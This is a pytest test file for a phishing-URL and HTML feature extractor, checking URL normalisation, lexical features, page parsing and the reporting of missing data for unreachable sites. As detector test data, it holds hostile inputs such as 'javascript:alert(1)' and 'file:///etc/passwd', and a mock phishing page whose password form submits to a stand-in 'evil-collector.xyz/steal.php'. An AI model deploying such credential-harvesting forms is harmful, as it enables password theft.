"""Unit tests for live URL validation, lexical extraction, HTML parsing, and failure honesty."""

from __future__ import annotations

from unittest.mock import MagicMock

import pytest
from requests.exceptions import ConnectionError as ReqConnectionError, SSLError, Timeout

from src.config import MODEL_PATH
from src.feature_extractor import (
    extract_live_features,
    extract_url_features,
    parse_html_features,
    validate_and_normalize_url,
)
from src.model_loader import load_model_bundle


@pytest.fixture(scope="module")
def expected_features() -> list[str]:
    return load_model_bundle(MODEL_PATH).features


def test_url_validation_and_normalization():
    norm, notes = validate_and_normalize_url("example.com/")
    assert norm == "https://example.com"
    assert any("https://" in n for n in notes)

    norm2, _ = validate_and_normalize_url("http://sub.example.com/login?id=1")
    assert norm2 == "http://sub.example.com/login?id=1"

    for bad in ["", "   ", "javascript:alert(1)", "file:///etc/passwd", "ftp://example.com", "https://bad host.com", "notadomain"]:
        with pytest.raises(ValueError):
            validate_and_normalize_url(bad)


def test_url_lexical_features():
    f_root = extract_url_features("https://www.example.com")
    assert f_root["URLLength"] == len("https://www.example.com")
    assert f_root["DomainLength"] == len("www.example.com")
    assert f_root["IsDomainIP"] == 0
    assert f_root["NoOfSubDomain"] == 1
    assert f_root["TLD"] == "com"
    assert f_root["TLDLength"] == 3
    assert f_root["IsHTTPS"] == 1
    assert f_root["PathLength"] == 0
    assert f_root["PathDepth"] == 0
    assert f_root["NoOfOtherSpecialCharsInURL"] == 1  # dot between www and example
    assert f_root["NoOfLettersInURL"] == 10  # www + example

    f_uk = extract_url_features("https://www.bbc.co.uk")
    assert f_uk["NoOfSubDomain"] == 1
    assert f_uk["TLD"] == "uk"

    f_ip = extract_url_features("http://192.0.2.10/login%20verify?a=1&b=2")
    assert f_ip["IsDomainIP"] == 1
    assert f_ip["IsHTTPS"] == 0
    assert f_ip["HasObfuscation"] == 1
    assert f_ip["NoOfObfuscatedChar"] == 1
    assert f_ip["HasSensitiveWord"] == 1
    assert f_ip["NoOfEqualsInURL"] == 2
    assert f_ip["NoOfQMarkInURL"] == 1
    assert f_ip["NoOfAmpersandInURL"] == 1
    assert f_ip["PathLength"] == len("/login%20verify")
    assert f_ip["PathDepth"] == 1
    assert f_ip["TLD"] == "10"


def test_parse_html_features_legit_and_phish():
    legit_html = """<!doctype html>
    <html><head>
      <title>Acme Corp - Official Site</title>
      <meta name="description" content="Official Acme website.">
      <meta name="viewport" content="width=device-width, initial-scale=1.0">
      <link rel="icon" href="/favicon.ico">
      <link rel="stylesheet" href="/style.css">
      <script src="/app.js"></script>
    </head><body>
      <img src="/logo.png" alt="Logo">
      <a href="/about">About</a>
      <a href="/contact">Contact</a>
      <a href="https://twitter.com/acme">Twitter</a>
      <footer>© 2026 Acme Corp. All rights reserved.</footer>
    </body></html>"""

    feats, title = parse_html_features(
        legit_html,
        "https://www.acme.com",
        is_https=1,
        robots_flag=1,
        has_url_redirect=0,
        has_self_redirect=0,
    )
    assert title == "Acme Corp - Official Site"
    assert feats["HasTitle"] == 1
    assert feats["DomainTitleMatchScore"] == 100.0
    assert feats["HasFavicon"] == 1
    assert feats["IsResponsive"] == 1
    assert feats["HasDescription"] == 1
    assert feats["HasSocialNet"] == 1
    assert feats["HasCopyrightInfo"] == 1
    assert feats["NoOfImage"] == 1
    assert feats["NoOfCSS"] == 1
    assert feats["NoOfJS"] == 1
    assert feats["ResourceCount"] == 3
    assert feats["NoOfSelfRef"] == 2
    assert feats["NoOfExternalRef"] == 1
    assert feats["TotalRefs"] == 3
    assert feats["TrustSignals"] == 6
    assert feats["PasswordNoCopyright"] == 0

    phish_html = """<html><head><title>Verify Now</title></head>
    <body>
      <form action="https://evil-collector.xyz/steal.php">
        <input type="hidden" name="token" value="abc">
        <input type="password" name="pwd">
        <input type="submit" value="Login">
      </form>
      <a href="#">Help</a>
      <a href="javascript:void(0)">Reset</a>
      <iframe src="https://ads.example.net"></iframe>
      <script>window.open('http://evil.xyz'); alert('urgent');</script>
      <p>Update your bank credit card and crypto wallet payment immediately.</p>
    </body></html>"""

    p_feats, _ = parse_html_features(
        phish_html,
        "http://secure-login.xyz",
        is_https=0,
        robots_flag=None,  # simulate unavailable robots.txt
        has_url_redirect=0,
        has_self_redirect=0,
    )
    assert p_feats["HasExternalFormSubmit"] == 1
    assert p_feats["HasHiddenFields"] == 1
    assert p_feats["HasPasswordField"] == 1
    assert p_feats["HasSubmitButton"] == 1
    assert p_feats["PasswordNoCopyright"] == 1
    assert p_feats["Bank"] == 1
    assert p_feats["Pay"] == 1
    assert p_feats["Crypto"] == 1
    assert p_feats["NoOfEmptyRef"] == 2
    assert p_feats["NoOfiFrame"] == 1
    assert p_feats["NoOfPopup"] == 2
    assert p_feats["Robots"] is None
    assert p_feats["TrustSignals"] is None  # MUST NOT invent partial TrustSignals sum


def test_url_only_mode_does_not_invent_html_features(expected_features):
    res = extract_live_features("https://www.google.com", expected_features, fetch_live=False)
    assert res.fetch_status == "url_only"
    assert len(res.missing_features) == 34  # 60 total - 26 URL/lexical features
    assert res.features["LineOfCode"] is None
    assert res.features["TotalRefs"] is None
    assert res.features["Robots"] is None
    assert res.features["TrustSignals"] is None
    assert res.features["URLLength"] == len("https://www.google.com")


@pytest.mark.parametrize(
    "exc, expected_status",
    [
        (ReqConnectionError("DNS failed"), "connection_error"),
        (Timeout("read timed out"), "timeout"),
        (SSLError("cert invalid"), "ssl_error"),
    ],
)
def test_unreachable_sites_never_fabricate_features(expected_features, exc, expected_status):
    mock_sess = MagicMock()
    mock_sess.get.side_effect = exc

    res = extract_live_features(
        "https://offline.invalid",
        expected_features,
        fetch_live=True,
        session=mock_sess,
    )
    assert res.fetch_status == expected_status
    assert res.error_message is not None
    assert res.features["LineOfCode"] is None
    assert res.features["HasTitle"] is None
    assert res.features["TotalRefs"] is None
    assert res.features["TrustSignals"] is None
    assert len(res.missing_features) == 34


def test_http_403_skips_parsing_challenge_page(expected_features):
    mock_resp = MagicMock()
    mock_resp.status_code = 403
    mock_resp.url = "https://protected.example.com"
    mock_resp.headers = {"Content-Type": "text/html"}
    mock_resp.history = []

    mock_sess = MagicMock()
    mock_sess.get.return_value = mock_resp

    res = extract_live_features(
        "https://protected.example.com",
        expected_features,
        fetch_live=True,
        session=mock_sess,
    )
    assert res.fetch_status == "http_error"
    assert res.http_status == 403
    assert res.features["LineOfCode"] is None
    assert res.features["NoOfURLRedirect"] == 0
    assert res.features["NoOfSelfRedirect"] == 0
    assert "LineOfCode" in res.missing_features
